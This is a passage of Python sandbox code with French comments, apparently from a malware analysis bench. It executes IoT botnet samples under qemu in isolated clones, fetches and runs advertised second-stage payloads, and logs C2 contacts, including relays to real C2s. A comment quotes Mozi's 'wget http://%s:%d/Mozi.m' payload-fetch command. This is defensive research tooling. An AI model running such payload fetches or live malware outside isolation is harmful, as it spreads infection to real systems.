def _executions(dossier: Path, traces: dict, elfs: dict) -> list[dict]:
    """Sections par charge exécutée (traces.sections) ; chaque ELF exécuté encore présent dans /tmp est gardé
    CHIFFRÉ comme une charge (charges/<sha256>.zip), jamais en clair."""
    empreintes = {ch: hashlib.sha256(b).hexdigest() for ch, b in elfs.items()}
    try:
        strace = (dossier / "strace.txt").read_bytes()[:MAX_STRACE].decode("utf-8", "replace")
    except OSError:
        strace = ""
    secs = tr.sections(strace, traces, empreintes, _lire_trace(dossier / "hote.txt"))
    for s in secs:
        sha = s.get("sha256")
        if s["genre"] == "charge" and sha and s["chemin"] in elfs:
            z = dossier / "charges" / f"{sha}.zip"
            if not z.exists():
                _ecrire_atomique_octets(z, zipae.ecrire([(sha, elfs[s["chemin"]])]))
            s["gardee"] = True
    return secs


RELANCES_MAX = 2
DUREE_RELANCE = 60
_MACHINES = {183: "aarch64", 40: "arm", 62: "x86_64", 3: "i386"}


def arch_elf(b: bytes) -> str | None:
    """Architecture d'un ELF lue dans son en-tête (e_machine, boutisme de EI_DATA) ; None si inconnue.
    MIPS : mips (grand-boutiste) ou mipsel selon EI_DATA."""
    if len(b) < 20 or b[:4] != b"\x7fELF" or b[5] not in (1, 2):
        return None
    m = int.from_bytes(b[18:20], "little" if b[5] == 1 else "big")
    if m == 8:
        return "mipsel" if b[5] == 1 else "mips"
    return _MACHINES.get(m)


def choisir_relances(elfs: dict, deja: set[str]) -> list[tuple[str, str, bytes]]:
    """Copies ELF déposées par la charge à rejouer sous qemu -strace (#4574, 0.9.2) : empreintes distinctes, jamais
    l'échantillon ni une charge déjà tracée (deja = empreintes), architecture reconnue ; RELANCES_MAX au plus,
    chemins triés (reproductible). Retour : (chemin, arch, octets)."""
    vues, out = set(deja), []
    for chemin in sorted(elfs):
        b = elfs[chemin]
        sha = hashlib.sha256(b).hexdigest()
        a = arch_elf(b)
        if sha in vues or a is None:
            continue
        vues.add(sha)
        out.append((chemin, a, b))
        if len(out) >= RELANCES_MAX:
            break
    return out


def argument_session(chemin: str, commandes: list[str]) -> str | None:
    """Argument que la session passait à cette charge (0.11.3) : « ./pkgd.armv4l TelnetAxisV2 » → TelnetAxisV2.
    Nom de fichier en mot entier, suivi d'un seul mot [A-Za-z0-9_.-]{1,32} ; première occurrence. Sinon None :
    relancée sans argument, la charge répondait « No instructions given. » (terrain gk6 09/12)."""
    nom = re.escape(chemin.rsplit("/", 1)[-1])
    # Lancement seulement : « ./nom », « /chemin/nom » ou « nom » en tête de commande (début, ;, &&, ||, (, |) ;
    # jamais l'argument d'un cp/mv/rm/chmod/wget (revue 0.11.3).
    motif = re.compile(r"(?:(?:^|[;&|(]\s*)(?:\./|/[^\s;&|()]*/)?|(?<=\s)(?:\./|/[^\s;&|()]*/))" + nom
                       + r"\s+([A-Za-z0-9_.-]{1,32})(?=$|[\s;&|)>])")
    for c in commandes:
        m = motif.search(c)
        if m:
            return m.group(1)
    return None


def _relancer(clone: Clone, dossier: Path, elfs: dict, deja: set[str], compte: str,
              commandes: list[str] | None = None) -> list[dict]:
    """Rejoue chaque copie choisie dans le MÊME clone (même puits, capture toujours ouverte), trace en
    relances/<n>.txt ; les sections produites portent genre « relance » et le chemin d'origine."""
    out = []
    choix = choisir_relances(elfs, deja)
    if choix:
        (dossier / "relances").mkdir(mode=0o750, exist_ok=True)
    for i, (chemin, a, b) in enumerate(choix, 1):
        f = f"r{i}"
        sha = hashlib.sha256(b).hexdigest()
        res: dict = {"chemin": chemin, "arch": a, "sha256": sha, "taille": len(b), "fichier": f"relances/{i}.txt"}
        try:
            _copier(clone, b, f)
            arg = argument_session(chemin, commandes or [])
            if arg:
                res["argument"] = arg
            r = _executer(clone, a, DUREE_RELANCE, dossier, compte, f, dossier / "relances" / f"{i}.txt",
                          dossier / "relances" / f"{i}.sortie", arg=arg, hote=dossier / "relances" / f"{i}.hote")
            res.update({"code_sortie": r["code_sortie"], "echeance": r["echeance"], "strace": r["strace"],
                        "trace_hote": r.get("trace_hote")})
            texte = _lire_trace(dossier / "relances" / f"{i}.txt")
            secs = tr.sections(texte, {}, {}, _lire_trace(dossier / "relances" / f"{i}.hote"))
            if secs:
                s = secs[0]
                s.update({"genre": "relance", "chemin": chemin, "sha256": sha})
                res["section"] = s
                # #4631 : la même copie vue de l'hôte (démons après setsid) et ses enfants natifs
                for s2 in secs[1:]:
                    if s2["genre"] == "emulateur":
                        s2.update({"chemin": chemin, "sha256": sha})
                res["sections_hote"] = [s2 for s2 in secs[1:] if s2.get("trace") == "hote"]
            z = dossier / "charges" / f"{sha}.zip"
            if not z.exists():
                _ecrire_atomique_octets(z, zipae.ecrire([(sha, b)]))
        except ErreurBanc as e:
            res["erreur"] = e.raison
        out.append(res)
    return out


# --- Seconde charge (#4657) -------------------------------------------------------------------------------------------
# Un ver annonce son propre serveur dans ses exploits de propagation (Mozi : « wget http://%s:%d/Mozi.m », adresse
# gabarit 192.168.1.1:8088, serveur réel sur un port TCP ALÉATOIRE du clone). La seconde charge est demandée DANS le
# clone, à sa propre adresse (verbe `tirer`, jamais l'adresse annoncée), pendant que la charge vit ; puis, après la
# fenêtre de la charge et les relances, déposée (/tmp/banc/s1) et exécutée comme elle, sous qemu -strace, et ÉVALUÉE.
DUREE_SECONDE = 90
VIE_CLONE = 600       # = RuntimeMaxSec de secubox-sas-banc@.service
RESERVE_VIE = 45      # relevés, capture et arrêt après la seconde charge
SECONDE_FENETRE_MIN = 15
RELEVE_PROCESSUS = 5.0
PREUVES_MAX = 5
SECONDE_MAX = 20 << 20
SECONDES_MAX = 3
TIRAGES_MAX = 4 * SECONDES_MAX
PORTS_ECOUTE_MAX = 4
LECTURE_C2_MAX = 4 << 20
DELAI_TIRAGE = 30
FICHIER_SECONDE = "s1"
_URL_ANNONCEE = re.compile(rb"https?://[A-Za-z0-9.-]{1,253}:([0-9]{1,5})/([A-Za-z0-9][A-Za-z0-9._-]{0,63})")
# Options de qemu-user suivies d'une valeur (ligne de commande « qemu-ARCH-static -strace -E K=V … FICHIER ARG »).
_QEMU_OPT_VALEUR = frozenset({"-E", "-U", "-L", "-s", "-cpu", "-B", "-R", "-d", "-D", "-p", "-g", "-0", "-seed",
                              "-trace", "-plugin"})
_APPEL_QEMU = re.compile(r"^\d+ [a-z_0-9]+\(", re.M)


def _nom_lance(proc: dict) -> str:
    """Nom du fichier lancé. Sous qemu (le ctl lance qemu-ARCH-static explicitement, binfmt pour les enfants
    étrangers) : premier mot qui n'est ni une option ni sa valeur ; sinon premier mot de la ligne de commande."""
    cmd = proc.get("cmdline") if isinstance(proc.get("cmdline"), str) else ""
    exe = proc.get("exe") if isinstance(proc.get("exe"), str) else ""
    mots = [m for m in cmd.split(" ") if m]
    if os.path.basename(exe).startswith("qemu-"):
        i = 1
        while i < len(mots):
            if mots[i] in _QEMU_OPT_VALEUR:
                i += 2
            elif mots[i].startswith("-"):
                i += 1
            else:
                return os.path.basename(mots[i])
        return ""
    return os.path.basename(mots[0]) if mots else ""


def _charge_vue(proc: dict) -> bool:
    """Processus d'une charge : seul l'émulateur qemu en est (l'init du clone est busybox natif) ; une charge
    étrangère lancée par binfmt tourne aussi sous qemu, même renommée ou effacée."""
    exe = proc.get("exe") if isinstance(proc.get("exe"), str) else ""
    return os.path.basename(exe).startswith("qemu-")


def _preuve(x: dict) -> dict:
    return {k: x.get(k) for k in ("pid", "exe", "cmdline", "comm")}


def _annonces(dossier: Path) -> list[tuple[int, str]]:
    """(port, nom) annoncés dans ce que le puits a reçu de la victime (c2/*, flux.jsonl), lus sans suivre de lien,
    4 Mo au plus ; %20 décodé ; SECONDES_MAX au plus, du plus vu au moins vu."""
    compte: dict[tuple[int, str], int] = {}
    lu = 0
    try:
        c2 = sorted(p for p in (dossier / "c2").iterdir() if p.name.endswith(".bin"))[:2000]
    except OSError:
        c2 = []
    for f in c2 + [dossier / "flux.jsonl"]:
        if lu >= LECTURE_C2_MAX:
            break
        b = _lire_borne(f, min(1 << 20, LECTURE_C2_MAX - lu))
        if not b:
            continue
        lu += len(b)
        for port, nom in _URL_ANNONCEE.findall(b.replace(b"%20", b" ")):
            k = (int(port), nom.decode())
            if 1 <= k[0] <= 65535 and ".." not in k[1]:
                compte[k] = compte.get(k, 0) + 1
    return [k for k, _ in sorted(compte.items(), key=lambda x: (-x[1], x[0]))][:SECONDES_MAX]


def _tirer_seconde(clone: Clone, port: int, nom: str) -> tuple[dict, bytes | None]:
    """GET http://<clone>:port/nom DANS le clone (verbe `tirer`) ; corps lu borné (20 Mo), 30 s au plus."""
    res: dict = {"port": port, "nom": nom, "statut": "echec", "taille": None, "sha256": None}
    try:
        p = clone.tirer(port, nom, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
    except (ErreurBanc, OSError):
        return res, None
    minuteur = threading.Timer(DELAI_TIRAGE, _clore, args=(p, 5))
    minuteur.start()
    try:
        corps = p.stdout.read(SECONDE_MAX + 1)
        trop = len(corps) > SECONDE_MAX
    except (OSError, ValueError):
        corps, trop = b"", False
    finally:
        minuteur.cancel()
    if trop:
        _clore(p)
        res["statut"] = "trop_grande"
        return res, None
    try:
        rc = p.wait(timeout=DELAI_TIRAGE)
    except subprocess.TimeoutExpired:
        _clore(p)
        rc = None
    if rc != 0 or not corps:
        res["statut"] = "refus_ou_vide"
        return res, None
    res.update(statut="tiree", taille=len(corps), sha256=hashlib.sha256(corps).hexdigest())
    return res, corps


def _suivre_annonces(rapport: dict, clone: Clone, dossier: Path, ecoute: list[int], secondes: dict) -> None:
    """Le port annoncé est souvent un gabarit : chaque nom annoncé est aussi demandé sur les ports TCP que le clone a
    ouverts (le modèle n'en ouvre aucun), toujours à l'adresse du clone. S'arrête à la première seconde charge tirée ;
    octets gardés en mémoire (secondes[sha]) et CHIFFRÉS dans charges/<sha>.zip, jamais en clair sur disque."""
    secs = rapport.setdefault("secondes_charges", [])
    if any(x["statut"] == "tiree" for x in secs) or len(secs) >= TIRAGES_MAX:
        return
    annonces = _annonces(dossier)
    if not annonces:
        return
    vus = {(x["port"], x["nom"]) for x in secs}
    ports = [p for p in ecoute][:PORTS_ECOUTE_MAX]
    for port, nom in annonces + [(p, n) for p in ports for _, n in annonces]:
        if (port, nom) in vus or len(secs) >= TIRAGES_MAX:
            continue
        vus.add((port, nom))
        r, b = _tirer_seconde(clone, port, nom)
        r["annonce"] = (port, nom) in annonces
        if b is not None:
            r["identique_a_la_charge"] = r["sha256"] == rapport.get("sha256")
            z = dossier / "charges" / f"{r['sha256']}.zip"
            if not z.exists():
                _ecrire_atomique_octets(z, zipae.ecrire([(r["sha256"], b)]))
            secondes[r["sha256"]] = b
        secs.append(r)
        if b is not None:
            return


class _Observateur(threading.Thread):
    """Relevés des processus du clone toutes les RELEVE_PROCESSUS s (×ECHELLE) jusqu'à arret ; `rappel(procs, ports)`
    pour chaque relevé lisible. Jamais d'exception hors du fil."""

    def __init__(self, clone: Clone, rappel):
        super().__init__(daemon=True)
        self.clone, self.rappel = clone, rappel
        self.arret = threading.Event()
        self.releves = 0
        self.erreur: str | None = None

    def run(self) -> None:
        while not self.arret.is_set():
            try:
                procs, ports = self.clone.processus()
                if procs is not None:
                    self.releves += 1
                    self.rappel(procs, ports)
            except Exception as e:  # noqa: BLE001 — l'observation ne fait jamais échouer le passage
                self.erreur = type(e).__name__
            self.arret.wait(RELEVE_PROCESSUS * ECHELLE)

    def finir(self) -> None:
        self.arret.set()
        self.join(30)


def _observer_charge(rapport: dict, clone: Clone, dossier: Path, secondes: dict) -> _Observateur:
    """Évaluation EXPLICITE de l'exécution de la charge pendant sa fenêtre : execution_charge = executee (preuves :
    processus qemu du clone) | non_vue (relevés faits, aucun) | non_evaluee (aucun relevé lisible). Charge vue :
    suivi des annonces de seconde charge (tirage pendant qu'elle vit, son serveur meurt avec elle)."""
    ev: dict = {"statut": "non_evaluee", "releves": 0, "preuves": []}
    rapport["execution_charge"] = ev

    def rappel(procs: list[dict], ports: list[int]) -> None:
        ev["releves"] += 1
        pids = {p["pid"] for p in ev["preuves"]}
        for x in procs:
            if _charge_vue(x) and len(ev["preuves"]) < PREUVES_MAX and x.get("pid") not in pids:
                ev["preuves"].append(_preuve(x))
                pids.add(x.get("pid"))
        ev["statut"] = "executee" if ev["preuves"] else "non_vue"
        if ev["preuves"]:
            ev["ports_ecoute"] = sorted(set(ev.get("ports_ecoute", [])) | set(ports))[:16]
            _suivre_annonces(rapport, clone, dossier, ports, secondes)

    o = _Observateur(clone, rappel)
    o.start()
    return o


def _statut_seconde(es: dict) -> str:
    """executee (processus vu) | non_executable (126/127, arch inconnue) | executee_sortie (sortie avant tout relevé,
    appels système tracés : elle a tourné puis quitté, ex. instance unique) | non_vue."""
    if es["preuves"]:
        return "executee"
    if es.get("raison") == "arch_inconnue" or es.get("code_sortie") in (126, 127):
        return "non_executable"
    if es.get("code_sortie") is not None and es.get("appels_traces"):
        return "executee_sortie"
    return "non_vue"


def _executer_seconde(clone: Clone, dossier: Path, rapport: dict, secondes: dict, compte: str,
                      debut_clone: float) -> None:
    """Seconde charge tirée : déposée en /tmp/banc/s1 puis exécutée comme la charge (qemu -strace, même compte),
    même identique à elle, pendant DUREE_SECONDE s (bornée par la vie restante du clone) ; évaluée par relevés."""
    tiree = next((x for x in rapport.get("secondes_charges") or [] if x.get("statut") == "tiree"), None)
    if tiree is None or tiree["sha256"] not in secondes:
        return
    b = secondes[tiree["sha256"]]
    es: dict = {"nom": tiree["nom"], "port": tiree["port"], "sha256": tiree["sha256"], "taille": len(b),
                "identique_a_la_charge": tiree.get("identique_a_la_charge"), "fichier": FICHIER_SECONDE,
                "statut": "non_vue", "releves": 0, "preuves": [], "code_sortie": None, "echeance": None}
    rapport["execution_seconde"] = es
    a = arch_elf(b)
    fenetre = min(DUREE_SECONDE, int(VIE_CLONE - RESERVE_VIE - (time.monotonic() - debut_clone) / max(ECHELLE, 1e-6)))
    if a is None:  # jamais lancée : ni qemu pour elle, ni script
        es["raison"] = "arch_inconnue"
        es["statut"] = _statut_seconde(es)
        return
    if fenetre < SECONDE_FENETRE_MIN:
        es["statut"], es["raison"] = "non_evaluee", "vie_du_clone"
        return
    es.update(arch=a, duree=fenetre)
    d = dossier / "seconde"
    d.mkdir(mode=0o750, exist_ok=True)

    def rappel(procs: list[dict], _ports: list[int]) -> None:
        es["releves"] += 1
        pids = {p["pid"] for p in es["preuves"]}
        for x in procs:
            if _charge_vue(x) and _nom_lance(x) == FICHIER_SECONDE and len(es["preuves"]) < PREUVES_MAX \
                    and x.get("pid") not in pids:
                es["preuves"].append(_preuve(x))
                pids.add(x.get("pid"))

    try:
        _copier(clone, b, FICHIER_SECONDE)
        o = _Observateur(clone, rappel)
        o.start()
        try:
            r = _executer(clone, a, fenetre, dossier, compte, FICHIER_SECONDE, d / "strace.txt", d / "sortie.txt",
                          hote=d / "hote.txt")
        finally:
            o.finir()
        es.update(code_sortie=r["code_sortie"], echeance=r["echeance"], strace=r["strace"],
                  trace_hote=r.get("trace_hote"), fin_processus_s=r.get("fin_processus_s"))
        es["appels_traces"] = len(_APPEL_QEMU.findall(_lire_trace(d / "strace.txt")))
        secs = tr.sections(_lire_trace(d / "strace.txt"), {}, {}, _lire_trace(d / "hote.txt"))
        if secs:
            secs[0].update({"genre": "seconde", "chemin": f"/tmp/banc/{FICHIER_SECONDE}", "sha256": tiree["sha256"]})
            es["section"] = secs[0]
    except ErreurBanc as e:
        es["erreur"] = e.raison
    es["statut"] = _statut_seconde(es)


def _passer_verrouille(c: Chemins, octets: bytes, arch: str, duree: int, catalogue: Path | None = None,
                       info: dict | None = None, compte: str = "invite") -> Path:
    ident = time.strftime("%Y%m%d%H%M%S", time.gmtime()) + "-" + secrets.token_hex(4)
    dossier = c.passages / ident
    (dossier / "charges").mkdir(parents=True, mode=0o750)
    clone = Clone(c, "banc-" + ident)
    rapport: dict = {"id": ident, "arch": arch, "sha256": hashlib.sha256(octets).hexdigest(), "taille": len(octets),
                     "duree": duree, "compte": compte, "debut": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "echeance": False,
                     "code_sortie": None, "strace": None, "pcap": False, "fichiers": [], "couche_haute_tronquee": None,
                     "erreur": None, "contacts": [], "c2": [], "catalogue": [], "contacts_total": 0,
                     "contacts_groupes": [], "c2_total": 0, "c2_groupes": [], "agents_c2": [], "persistance": [],
                     "textes": [], "executions": [], "traces_enfants": [], "relances": [], "execution_charge": None,
                     "secondes_charges": [], "execution_seconde": None, "relais_autorise": []}
    if info is not None:
        rapport["rejeu"] = {"session": info.get("session"), "decor": info.get("decor"), "etapes": len(info["commandes"]),
                            "logins": int(info.get("logins") or 0),
                            "chaine": [str(x)[:64] for x in (info.get("chaine") or [])][:4],
                            "debuts": [x["n"] for x in info["commandes"] if x.get("session")],
                            "commandes": [str(x["commande"])[:DEPART_COMMANDE_MAX] for x in info["commandes"][:rj.ETAPES_MAX]]}
    capture = False
    allume = False  # 0.35.0 : clone gardé ALLUMÉ en sursis (C2 vivant), jamais arrêté par ce passage
    sorties: dict = {}
    elfs: dict = {}
    secondes: dict = {}
    repere = (time.time(), _uptime())
    try:
        # 0.10.0 : l'échantillon (ou le script de la session) gardé CHIFFRÉ dans le passage, pour l'archive complète.
        (dossier / "echantillon").mkdir(mode=0o750)
        _ecrire_atomique_octets(dossier / "echantillon" / f"{rapport['sha256']}.zip",
                                zipae.ecrire([(rapport["sha256"], octets)]))
        rapport["catalogue"] = _deposer_catalogue(catalogue, dossier)
        _ecrire_depart(dossier, rapport, info)
        # #4634 : réglage du simulateur de C2 (et du relais Tor, coupé par défaut) lu par le puits pour ce passage.
        reglage_c2 = lire_c2()
        _relais_par_passage(c, ident, rapport, reglage_c2)
        rapport["c2_reglage"] = {"reponse": reglage_c2["reponse"], "relais_tor": bool(reglage_c2.get("relais")),
                                 "adaptateurs": reglage_c2.get("adaptateurs", True),
                                 "relais_refus": reglage_c2.get("relais_refus")}
        _ecrire_atomique(c.run / "c2.json", json.dumps(reglage_c2) + "\n")
        # #4657 : téléchargements de la session, seuls relayés par le puits (écrit AVANT le passage courant).
        # #4666 : les chargeurs à hôte-gabarit (Mozi) sont résolus vers les C2 connus de l'échantillon, pour que la
        # charge soit COLLECTÉE quand le clone contacte le vrai C2 à l'exécution.
        c2_connus = rg.c2_de_l_echantillon(c.passages, rapport["sha256"], RELAIS_PASSAGE_MAX, exclure=ident)
        rapport["relais_autorise"] = ecrire_autorise(
            dossier, [x["commande"] for x in info["commandes"]] if info is not None else None, c2_connus)
        _ecrire_atomique(c.passage_courant, ident + "\n")
        clone.creer()
        # Revue finale #4574 : la preuve est refaite JUSTE AVANT le démarrage (table nft rechargée, pont ou puits tombés
        # pendant la création du clone) ; refus ⇒ clone jamais démarré, détruit par le finally.
        if not c.puits_pret.exists() or ctl("preuve", delai=30).returncode != 0:
            audit("banc_refus", ident, "preuve_isolement")
            raise ErreurBanc("preuve_isolement")
        debut_clone = time.monotonic()  # vie du clone (RuntimeMaxSec) comptée dès son démarrage
        clone.demarrer()
        _copier(clone, octets)
        capture = ctl("capture-debut", ident, clone.veth()).returncode == 0
        rapport["pcap"] = capture
        repere = (time.time(), _uptime())
        # #4657 : exécution de la charge évaluée par relevés pendant sa fenêtre ; seconde charge annoncée tirée du clone.
        obs = _observer_charge(rapport, clone, dossier, secondes)
        try:
            rapport.update(_executer(clone, arch, duree, dossier, compte))
        finally:
            obs.finir()
        textes_tmp: list = []
        traces: dict = {}
        # clone vivant : le tmpfs disparaît à l'arrêt
        tmpfs = _relever_tmpfs(clone, sorties, compte, textes=textes_tmp, elfs=elfs, traces=traces)
        rapport["traces_enfants"] = _garder_traces(dossier, traces)
        rapport["executions"] = _executions(dossier, traces, elfs)
        # 0.9.2 : copies ELF déposées (déballées, souvent natives donc jamais tracées) rejouées sous qemu -strace.
        deja = {rapport["sha256"]} | {s["sha256"] for s in rapport["executions"]
                                      if s.get("sha256") and s.get("trace") == "qemu"}
        rapport["relances"] = _relancer(clone, dossier, elfs, deja, compte,
                                        [x["commande"] for x in info["commandes"]] if info is not None else None)
        if rapport["relances"]:
            avant = {f["chemin"] for f in tmpfs}
            t2: list = []
            tmpfs += [f for f in _relever_tmpfs(clone, sorties, compte, textes=t2, elfs={}, traces={})
                      if f["chemin"] not in avant]
            vus = {t["chemin"] for t in textes_tmp}
            textes_tmp += [t for t in t2 if t["chemin"] not in vus]
            for r in rapport["relances"]:
                rapport["executions"] += ([r["section"]] if r.get("section") else []) + (r.pop("sections_hote", None)
                                                                                         or [])
        # #4657 : seconde charge tirée pendant la fenêtre, exécutée APRÈS (la charge est tuée : son verrou d'instance
        # unique aussi), même compte, même capture ; nouveaux fichiers du tmpfs relevés ensuite.
        _executer_seconde(clone, dossier, rapport, secondes, compte, debut_clone)
        es = rapport.get("execution_seconde")
        if isinstance(es, dict) and es.get("arch"):
            if es.get("section"):
                rapport["executions"].append(es["section"])
            avant = {f["chemin"] for f in tmpfs}
            t3: list = []
            tmpfs += [f for f in _relever_tmpfs(clone, sorties, compte, textes=t3, elfs={}, traces={})
                      if f["chemin"] not in avant]
            vus = {t["chemin"] for t in textes_tmp}
            textes_tmp += [t for t in t3 if t["chemin"] not in vus]
        # 0.35.0 (#4666) : C2 vivant vu dans la capture (ELF seulement, jamais un rejeu de session) → clone gardé
        # ALLUMÉ : constat gk6, un clone arrêté puis redémarré garde le bot muet (verrou tenu, C2 jamais recontacté).
        vivant_en_cours = info is None and _c2_vivant_en_cours(dossier)
        if capture:  # capture close AVANT l'arrêt : le veth disparaît avec le clone (#4574)
            ctl("capture-fin", ident)
            capture = False
        if vivant_en_cours:
            allume = _garder_allume(c, clone, ident, octets, arch, compte, rapport)
        if allume:
            # Couche haute relevée seulement clone ARRÊTÉ (ctl) : différée, le clone reste vivant pour la vie.
            rapport["fichiers"] = tmpfs
            rapport["couche_haute_tronquee"] = False
            rapport["couche_haute_differee"] = True
            rapport["persistance"] = []
            rapport["textes"] = _garder_textes(dossier, charges_textes(dossier) + [("tmpfs", t) for t in textes_tmp])
            raise _Allume
        # Revue #4574 : couche haute relevée en root, donc clone ARRÊTÉ d'abord (plus rien ne modifie l'arbre).
        clone.arreter()
        haute, tronque = clone.couche_haute()
        rapport["fichiers"] = tmpfs + haute
        rapport["couche_haute_tronquee"] = tronque
        # Persistance (#4574, 0.9.0) : fichiers créés ou changés dans la couche haute sous /etc, /var/spool/cron,
        # /usr/lib, /var/cache, /var/tmp (crontab, init.d, caches du robot).
        rapport["persistance"] = [f for f in haute if persistant(str(f.get("chemin") or ""))]
        hautes = [("rootfs", t) for t in getattr(clone, "textes_haute", [])]
        prio = [x for x in hautes if persistant(x[1]["chemin"])]
        # #4657 : scripts texte relayés et exécutés à la volée (jamais écrits dans le clone), après la persistance.
        rapport["textes"] = _garder_textes(dossier, prio + charges_textes(dossier) + [("tmpfs", t) for t in textes_tmp]
                                           + [x for x in hautes if x not in prio])
    except _Allume:
        pass
    except ErreurBanc as e:
        rapport["erreur"] = e.raison
    except Exception as e:  # noqa: BLE001 — le clone est détruit quoi qu'il arrive
        rapport["erreur"] = "interne:" + type(e).__name__
    finally:
        if capture:
            ctl("capture-fin", ident)
        if allume and rapport["erreur"]:
            allume = False
        if not allume:  # clone allumé : <run>/passage et c2.json restent (trafic journalisé sous ce passage)
            _eteindre(c, clone)
        rapport["fin"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        try:
            flux = _lire_flux(dossier)
            # Listes bornées gardées telles quelles ; groupes et totaux sans plafond (#4574, terrain 08/12).
            rapport.update(analyser_pcap(dossier / "flux.pcap"))
            rapport["c2"] = [f for f in flux if f.get("fichier")]
            rapport["c2_groupes"], total = lire_c2_groupes(dossier)
            rapport["c2_total"] = max(total or 0, len(rapport["c2"]))
            rapport["agents_c2"] = ag.agreger(flux)  # #4661 : chronologie par agent (iothunt, DHT)
            rapport["relais_transparent"] = _audit_relais_transparent(ident, flux)  # #4675 : C2 relayés, masqués, audités
            rapport["collecte_hors_session"] = _collecte_hors_session(ident, flux, rapport)  # #4666 : par Tor
            if info is not None:
                sc = rj.scenario(info, sorties, flux, repere)
                rapport["rejeu"]["interrompu_a"] = sc["interrompu_a"]
                _ecrire_atomique(dossier / "scenario.json", json.dumps(sc, ensure_ascii=False, indent=1) + "\n", 0o640)
        except Exception as e:  # noqa: BLE001 — la synthèse ne doit jamais empêcher le rapport
            rapport["synthese_erreur"] = type(e).__name__
        try:  # #4634 : conversations du simulateur de C2 (et du relais Tor), extraits assainis
            rapport["c2_conversations"] = cv.lire(dossier)
        except Exception as e:  # noqa: BLE001 — jamais bloquant
            rapport["c2_conversations_erreur"] = type(e).__name__
        try:  # #4631 : extrait de chaque fichier déposé, contexte cron et persistance
            _contextes(dossier, rapport, elfs)
        except Exception as e:  # noqa: BLE001 — jamais bloquant
            rapport["extraits_erreur"] = type(e).__name__
        try:  # couche analyste (#4574) : exploits reconnus, techniques ATT&CK prouvées, impact, chronologie
            rapport["analyse"] = analyste.analyser(rapport, dossier)
        except Exception as e:  # noqa: BLE001 — l'analyse ne doit jamais empêcher le rapport
            rapport["analyse_erreur"] = type(e).__name__
        # #4666 : un C2 vivant garde le clone en sursis (SURSIS_S), ALLUMÉ si possible (0.35.0), sinon ARRÊTÉ ;
        # proposé AVANT toute destruction ; sinon, ou sur erreur, destruction immédiate comme avant.
        try:
            garde = not rapport["erreur"] and (allume or bool(pm.c2_vivant(rapport)))
        except Exception:  # noqa: BLE001 — dans le doute, détruire
            garde = False
        if garde:
            try:
                rapport["sursis"] = su.poser(c.run, ident, lambda nom: Clone(c, nom).detruire(), allume=allume)
                rapport["clone_detruit"] = False
                if allume:
                    audit("banc_passage", ident, "sursis_allume")
            except Exception as e:  # noqa: BLE001 — sursis impossible : destruction, jamais un clone sans état
                rapport["sursis_erreur"] = type(e).__name__
                garde = False
        if not garde:
            if allume:
                _eteindre(c, clone)
            rapport["clone_detruit"] = clone.detruire()
        rapport["sursis_allume"] = bool(garde and allume)
        _completer(dossier, rapport, elfs)
        _ecrire_atomique(dossier / "rapport.json", json.dumps(rapport, ensure_ascii=False, indent=1) + "\n", 0o640)
        if _rapport_pdf(dossier, rapport):
            _ecrire_atomique(dossier / "rapport.json", json.dumps(rapport, ensure_ascii=False, indent=1) + "\n", 0o640)
        try:  # SBX Vivarium (#4663) : un C2 vivant (échange établi) → PROPOSITION de permanence (jamais automatique)
            pm.proposer(c.run / "propositions.jsonl", rapport)
        except Exception as e:  # noqa: BLE001 — la proposition ne doit jamais empêcher le rapport
            rapport["proposition_erreur"] = type(e).__name__
        try:  # #4713 : registre des botnets (état prouvé) ; jamais bloquant pour le rapport
            bn = bt.mettre_a_jour_passage(c.passages.parent / "botnets", dossier, rapport,
                                          datetime.now(timezone.utc))
            if bn:
                rapport["botnet"] = bn
                _ecrire_atomique(dossier / "rapport.json", json.dumps(rapport, ensure_ascii=False, indent=1) + "\n", 0o640)
        except Exception as e:  # noqa: BLE001 — tracé dans rapport.json (réécrit), jamais bloquant
            rapport["botnet_erreur"] = type(e).__name__
            try:
                _ecrire_atomique(dossier / "rapport.json", json.dumps(rapport, ensure_ascii=False, indent=1) + "\n", 0o640)
            except OSError:
                pass
        try:  # #4713 : audits des réglages manuels de botnets déposés par l'API
            bt.relayer_audits(c.run / "audit-botnet", audit)
        except Exception as e:  # noqa: BLE001
            rapport["botnet_audit_erreur"] = type(e).__name__
        try:  # SBX Vivarium (#4663) : relaie les signalements déposés par le puits confiné → audit, puis les consomme
            _relayer_alertes_garde(c)
        except Exception as e:  # noqa: BLE001 — jamais bloquant, mais tracé dans le rapport
            rapport["signalements_erreur"] = type(e).__name__
        audit("banc_passage", ident, "erreur_" + rapport["erreur"].split(":")[0] if rapport["erreur"] else "fini")
    return dossier


APERCUS_MAX = 16
APERCU_LU = 1 << 20
_RE_C2 = re.compile(r"[0-9]{1,6}-[0-9A-Za-z._-]{1,80}\.bin")


def _lire_borne(p: Path, maxi: int = APERCU_LU) -> bytes | None:
    try:
        fd = os.open(p, os.O_RDONLY | os.O_NOFOLLOW | os.O_CLOEXEC)
    except OSError:
        return None
    with os.fdopen(fd, "rb") as f:
        if not stat.S_ISREG(os.fstat(f.fileno()).st_mode):
            return None
        return f.read(maxi)


def _textes_clairs(dossier: Path) -> dict[str, bytes]:
    """Entrées de textes.zip déchiffrées EN MÉMOIRE (nom d'entrée → octets) ; jamais écrites en clair."""
    b = _lire_borne(dossier / "textes.zip", zipae.ZIP_MAX)
    if not b:
        return {}
    try:
        return dict(zipae.lire_tout(b))
    except (zipae.ZipInvalide, ValueError):
        return {}


def apercus(dossier: Path, rapport: dict, elfs: dict) -> list[dict]:
    """Au plus APERCUS_MAX aperçus des fichiers cités : persistance, déposés (textes, ELF relevés), traces
    (relances, strace), c2, catalogue. Lecture d'octets seulement, jamais d'exécution."""
    textes = _textes_clairs(dossier)
    par_entree = {t.get("chemin"): textes.get(t.get("entree")) for t in rapport.get("textes") or []
                  if isinstance(t, dict)}
    par_sha = {hashlib.sha256(b).hexdigest(): b for b in elfs.values()}
    cand: list[tuple[str, bytes | None]] = []
    for p in rapport.get("persistance") or []:
        ch = str(p.get("chemin") or "")
        cand.append((ch, par_entree.get(ch) or par_sha.get(str(p.get("sha256")))))
    # #4657 : scripts texte relayés (zone « charge » de textes.zip), aperçu de genre charge_texte
    charges_txt = {str(t.get("chemin")) for t in rapport.get("textes") or []
                   if isinstance(t, dict) and t.get("zone") == "charge"}
    cand += [(ch, par_entree.get(ch)) for ch in sorted(charges_txt)]
    cand += [(ch, b) for ch, b in par_entree.items()]
    cand += sorted(elfs.items())
    for r in rapport.get("relances") or []:
